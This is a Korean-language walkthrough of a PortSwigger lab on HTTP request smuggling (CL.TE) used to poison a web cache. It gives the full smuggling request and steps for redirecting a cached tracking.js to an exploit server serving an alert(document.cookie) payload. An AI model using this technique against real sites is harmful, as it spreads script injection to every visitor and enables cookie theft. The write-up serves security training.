# HTTP 요청 스머글링으로 웹 캐시 포이즈닝하기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

요청 스머글링으로 웹 캐시를 오염.

## 풀이

CL.TE 밀반입으로 후속 요청을 공격자 호스트로 리다이렉트시키고, 그 리다이렉트 응답을 `tracking.js` 캐시에 심는다.

1. 블로그 글에서 "Next post" 요청에 다른 Host를 넣어 밀반입:

```
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 129
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: anything
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

후속 요청이 선택한 호스트의 `/post`로 리다이렉트됨을 확인한다.

2. 익스플로잇 서버에 `/post` 경로로 `text/javascript` 파일 `alert(document.cookie)`를 만든다.
3. Host를 익스플로잇 서버로 바꿔 같은 공격을 날려 캐시를 오염시킨 뒤, `GET /resources/js/tracking.js`를 요청해 응답이 익스플로잇 서버로의 리다이렉트인지 확인한다.
4. 몇 번 반복해 캐시 오염을 유지하면 피해자 방문 시 XSS가 실행된다.

## 포인트

- 밀반입으로 "다음 요청"을 임의 호스트로 리다이렉트 → 그 리다이렉트가 정적 JS 캐시에 저장되면 모든 방문자에게 전파.
